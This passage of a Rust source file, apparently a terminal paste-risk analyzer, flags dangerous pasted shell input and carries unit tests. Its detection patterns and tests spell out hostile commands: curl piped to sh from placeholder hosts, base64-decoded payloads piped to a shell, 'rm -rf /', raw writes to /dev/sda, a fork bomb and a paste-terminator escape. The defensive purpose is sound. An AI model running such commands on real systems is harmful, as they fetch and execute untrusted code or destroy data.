                let lower = basename(trimmed).to_ascii_lowercase();
                normalize_cmd(&lower)
            })
            .collect();
        let runner = words
            .iter()
            .any(|c| SHELLS.contains(&c.as_str()) || matches!(c.as_str(), "eval" | "source" | "."));
        if substitution && runner && words.iter().any(|c| FETCHERS.contains(&c.as_str())) {
            push(PasteRisk::Danger, FindingKind::DownloadPipeShell, Some(idx));
        }
        if substitution
            && runner
            && (lower.contains("base64 -d")
                || lower.contains("base64 --decode")
                || lower.contains("xxd -r"))
        {
            push(PasteRisk::Danger, FindingKind::EncodedPipeShell, Some(idx));
        }
        if piped_to_shell
            && (lower.contains("base64 -d")
                || lower.contains("base64 --decode")
                || lower.contains("xxd -r")
                || lower.contains("openssl enc -d")
                || lower.contains("openssl base64 -d"))
        {
            push(PasteRisk::Danger, FindingKind::EncodedPipeShell, Some(idx));
        }
        // Any other producer piped into a shell executes its
        // output just the same (`cat payload | sh`); the
        // fetcher/decoder cases above are the named subsets
        // (proof 17). A shell piping into another shell is
        // still execution of the first shell's output.
        if piped_to_shell
            && !cmds.iter().any(|c| FETCHERS.contains(&c.as_str()))
            && !(lower.contains("base64 -d")
                || lower.contains("base64 --decode")
                || lower.contains("xxd -r")
                || lower.contains("openssl enc -d")
                || lower.contains("openssl base64 -d"))
        {
            push(PasteRisk::Danger, FindingKind::PipeToShell, Some(idx));
        }
        // Download-then-exec, same line or later lines: a
        // token naming a file a fetcher wrote (directly, via
        // ./name, or as a shell's argument) executes it.
        {
            let exec_of_download = downloaded.iter().any(|path| {
                toks.iter().any(|t| {
                    t == path
                        || t.strip_prefix("./") == Some(path.as_str())
                        || *t == format!("./{}", basename(path))
                })
            });
            if exec_of_download {
                push(PasteRisk::Danger, FindingKind::DownloadThenExec, Some(idx));
            }
            for path in download_targets(&cmds, &toks) {
                if !downloaded.contains(&path) && downloaded.len() < 64 {
                    downloaded.push(path);
                }
            }
            // Same-line `curl -o tool … && ./tool`: the target
            // was registered after the check above, so re-check
            // against this line's own downloads when a command
            // separator follows the fetcher.
            if line.contains("&&") || line.contains(';') {
                // Attached output flags (`-o/tmp/tool`)
                // name the path inside the flag token, so
                // that counts as the download occurrence
                // (proof22).
                let names_path = |t: &String, path: &String| {
                    t == path
                        || t.strip_prefix("./") == Some(path.as_str())
                        || t.strip_prefix("-o") == Some(path.as_str())
                        || t.strip_prefix("--output=") == Some(path.as_str())
                        || t.strip_prefix("--output-document=") == Some(path.as_str())
                };
                let same_line = downloaded.iter().any(|path| {
                    toks.iter().filter(|t| names_path(t, path)).count() >= 2
                        || toks.iter().any(|t| *t == format!("./{}", basename(path)))
                });
                if same_line {
                    push(PasteRisk::Danger, FindingKind::DownloadThenExec, Some(idx));
                }
            }
        }
        if cmds.iter().any(|c| c == "rm") {
            let flags: String = toks
                .iter()
                .filter(|t| t.starts_with('-') && !t.starts_with("--"))
                .flat_map(|t| t[1..].chars())
                .collect();
            // Each long flag counts for itself only: one
            // `--force` counted as recursive+force (proof 18).
            let recursive = flags.contains('r')
                || flags.contains('R')
                || toks.iter().any(|t| t == "--recursive");
            let force = flags.contains('f') || toks.iter().any(|t| t == "--force");
            let rootish = toks
                .iter()
                .any(|t| matches!(t.as_str(), "/" | "~" | "~/" | "*" | "/*" | "$home"));
            if (recursive && force) || (recursive && rootish) {
                push(PasteRisk::Danger, FindingKind::RecursiveDelete, Some(idx));
            }
        }
        // Redirect spellings without a space (`>/dev/sda`,
        // `2>/dev/vda`) and device families past
        // sd/nvme/disk were missed (proof 18).
        let device_target = |t: &str| {
            let path = t
                .trim_start_matches(|c: char| c.is_ascii_digit())
                .trim_start_matches('>')
                .trim_start_matches("of=");
            [
                "/dev/sd",
                "/dev/nvme",
                "/dev/disk",
                "/dev/vd",
                "/dev/xvd",
                "/dev/mmcblk",
                "/dev/loop",
                "/dev/mapper/",
                "/dev/dm-",
                "/dev/hd",
            ]
            .iter()
            .any(|prefix| path.starts_with(prefix))
        };
        if toks.iter().any(|t| {
            t.starts_with("of=/dev/")
                || (device_target(t) && (lower.contains('>') || t.starts_with("of=")))
        }) || (cmds.iter().any(|c| c == "mkfs" || c.starts_with("mkfs."))
            && lower.contains("/dev/"))
        {
            push(PasteRisk::Danger, FindingKind::DeviceWrite, Some(idx));
        }
        if cmds.iter().any(|c| c == "chmod")
            && toks.iter().any(|t| {
                matches!(
                    t.as_str(),
                    "777" | "0777" | "a+rwx" | "ugo+rwx" | "+s" | "u+s" | "4755" | "6755"
                )
            })
        {
            push(PasteRisk::Notice, FindingKind::PermissiveChmod, Some(idx));
        }
        if lower.contains("histfile=")
            || lower.contains("history -c")
            || lower.contains("history -w")
            || lower.contains("unset histfile")
        {
            push(PasteRisk::Notice, FindingKind::HistoryTamper, Some(idx));
        }
        let squashed: String = lower.chars().filter(|c| !c.is_whitespace()).collect();
        if squashed.contains(":(){:|:&};:") || squashed.contains(":(){:|:&};") {
            push(PasteRisk::Danger, FindingKind::ForkBomb, Some(idx));
        }
    }

    // An unanalysed tail that would execute on paste is
    // Danger until proven otherwise: truncation must not
    // hide the submitting lines past the analysis cap.
    // (Round 6 required the *prefix* to already submit;
    // a submitting tail behind one huge unterminated line
    // read as merely "very long".) Bracketed paste inserts
    // the tail literally, so it stays a notice there.
    let risk = if truncated && !bracketed {
        PasteRisk::Danger
    } else {
        max_risk
    };
    let preview = non_blank
        .first()
        .map(|(_, l, _)| preview_line(l))
        .unwrap_or_default();
    PasteReport {
        risk,
        findings,
        lines: non_blank.len(),
        submitting_lines: submitting,
        truncated,
        preview,
    }
}

/// Escape one line for display: controls and hidden unicode
/// become visible `\u{…}`-style markers (short forms for the
/// common ones), length capped with an ellipsis.
fn preview_line(line: &str) -> String {
    let mut out = String::new();
    for c in line.chars() {
        if out.chars().count() >= MAX_PREVIEW_CHARS {
            out.push('…');
            break;
        }
        match c {
            '\t' => out.push_str("\\t"),
            c if c.is_control() || is_hidden_unicode(c) => {
                out.push_str(&format!("\\u{{{:x}}}", c as u32));
            }
            c => out.push(c),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn kinds(r: &PasteReport) -> Vec<FindingKind> {
        r.findings.iter().map(|f| f.kind).collect()
    }

    #[test]
    fn clean_single_line() {
        let r = analyze_paste("ls -la ~/projects", false);
        assert_eq!(r.risk, PasteRisk::Clean);
        assert_eq!(r.lines, 1);
        assert_eq!(r.submitting_lines, 0);
        assert!(r.summary().is_none());
        assert!(!r.should_confirm());
    }

    #[test]
    fn trailing_newline_submits_and_multiline() {
        let r = analyze_paste("ls\npwd\n", false);
        assert_eq!(r.lines, 2);
        assert_eq!(r.submitting_lines, 2);
        assert!(kinds(&r).contains(&FindingKind::AutoSubmits));
        assert!(kinds(&r).contains(&FindingKind::MultiLine));
        // Bracketed: inserted literally, nothing submits.
        let b = analyze_paste("ls\npwd\n", true);
        assert_eq!(b.submitting_lines, 0);
        assert!(!kinds(&b).contains(&FindingKind::AutoSubmits));
        // CRLF is one terminator, blank lines submit nothing.
        let c = analyze_paste("\r\n\r\nls\r\n", false);
        assert_eq!(c.submitting_lines, 1);
        assert_eq!(c.lines, 1);
    }

    #[test]
    fn download_pipe_shell_is_danger_and_confirms_when_submitting() {
        let r = analyze_paste("curl -fsSL https://example.invalid/x.sh | sh\n", false);
        assert_eq!(r.risk, PasteRisk::Danger);
        assert!(kinds(&r).contains(&FindingKind::DownloadPipeShell));
        assert!(r.should_confirm());
        // Same text without the newline only gets typed.
        let typed = analyze_paste("curl https://example.invalid/x | bash", false);
        assert_eq!(typed.risk, PasteRisk::Danger);
        assert!(!typed.should_confirm());
        // Bracketed paste does not run it either.
        assert!(!analyze_paste("wget -qO- https://e.invalid | zsh\n", true).should_confirm());
        // Downloading to a file is not the pattern.
        let ok = analyze_paste("curl -o x.sh https://example.invalid/x.sh\n", false);
        assert!(!kinds(&ok).contains(&FindingKind::DownloadPipeShell));
        // Piping into a non-shell is fine.
        let ok2 = analyze_paste("curl https://example.invalid | grep title\n", false);
        assert!(!kinds(&ok2).contains(&FindingKind::DownloadPipeShell));
    }

    #[test]
    fn argument_mentions_are_not_commands() {
        // `echo sudo rm -rf /` runs echo, not sudo/rm — but the
        // rm flag scan is token-based, so pin the command-word
        // behaviour for sudo and accept the conservative rm hit
        // only when rm is a command word.
        let r = analyze_paste("echo sudo is a word\n", false);
        assert!(!kinds(&r).contains(&FindingKind::PrivilegeEscalation));
        let r2 = analyze_paste("make; sudo make install\n", false);
        assert!(kinds(&r2).contains(&FindingKind::PrivilegeEscalation));
        let r3 = analyze_paste("echo 'a; sudo b'\n", false);
        assert!(!kinds(&r3).contains(&FindingKind::PrivilegeEscalation));
    }

    #[test]
    fn recursive_delete_shapes() {
        for s in [
            "rm -rf build\n",
            "rm -fr ~/x\n",
            "rm --recursive --force x\n",
            "rm -r /\n",
        ] {
            let r = analyze_paste(s, false);
            assert!(kinds(&r).contains(&FindingKind::RecursiveDelete), "{s}");
        }
        for s in ["rm file.txt\n", "rm -i *.log\n", "rm -r emptydir\n"] {
            let r = analyze_paste(s, false);
            assert!(!kinds(&r).contains(&FindingKind::RecursiveDelete), "{s}");
        }
    }

    #[test]
    fn controls_terminator_and_hidden_unicode() {
        let r = analyze_paste("ls\u{1b}[201~rm -rf /\n", true);
        assert!(kinds(&r).contains(&FindingKind::PasteTerminator));
        assert!(kinds(&r).contains(&FindingKind::EmbeddedControl));
        let h = analyze_paste("echo safe\u{202e}txt\n", false);
        assert!(kinds(&h).contains(&FindingKind::HiddenUnicode));
        assert!(!h.preview.contains('\u{202e}'));
        assert!(h.preview.contains("\\u{202e}"));
    }

    #[test]
    fn encoded_device_chmod_history_forkbomb() {
        assert!(kinds(&analyze_paste("echo aGk= | base64 -d | sh\n", false))
            .contains(&FindingKind::EncodedPipeShell));
        assert!(
            kinds(&analyze_paste("dd if=x.iso of=/dev/sda bs=4M\n", false))
                .contains(&FindingKind::DeviceWrite)
        );
        assert!(kinds(&analyze_paste("chmod 777 /tmp/x\n", false))
            .contains(&FindingKind::PermissiveChmod));
        assert!(!kinds(&analyze_paste("chmod +x script.sh\n", false))
            .contains(&FindingKind::PermissiveChmod));
        assert!(
            kinds(&analyze_paste("history -c; ls\n", false)).contains(&FindingKind::HistoryTamper)
        );
        assert!(kinds(&analyze_paste(":(){ :|:& };:\n", false)).contains(&FindingKind::ForkBomb));
    }

    #[test]
    fn leading_dash_and_preview_caps() {
        let r = analyze_paste("  -rf /\n", false);
        assert!(kinds(&r).contains(&FindingKind::LeadingDash));
        let long = "x".repeat(500);
        let r2 = analyze_paste(&long, false);
        assert!(r2.preview.chars().count() <= MAX_PREVIEW_CHARS + 1);
        assert!(r2.preview.ends_with('…'));
    }

    #[test]
    fn hostile_input_is_bounded() {
        // Multibyte at the truncation boundary must not panic.
        let mut s = "é".repeat(MAX_ANALYZE_BYTES);
        s.push_str("\ncurl https://e.invalid | sh\n");
        let r = analyze_paste(&s, false);
        assert!(r.truncated);
        assert!(r.findings.len() <= MAX_FINDINGS);
        // Empty / whitespace-only is clean.
        assert_eq!(analyze_paste("", false).risk, PasteRisk::Clean);
        assert_eq!(analyze_paste("  \n\n", false).lines, 0);
        // NULs and lone surrogates cannot exist in &str, but
        // every C0 control can.
        let controls: String = (0u8..32).map(|b| b as char).collect();
        let _ = analyze_paste(&controls, false);
    }

    #[test]
    fn summary_names_top_findings() {
        let r = analyze_paste("curl https://e.invalid | sh\n", false);
        let s = r.summary().unwrap();
        assert!(s.starts_with("paste warning:"), "{s}");
        assert!(s.contains("downloads piped into a shell"), "{s}");
    }
}
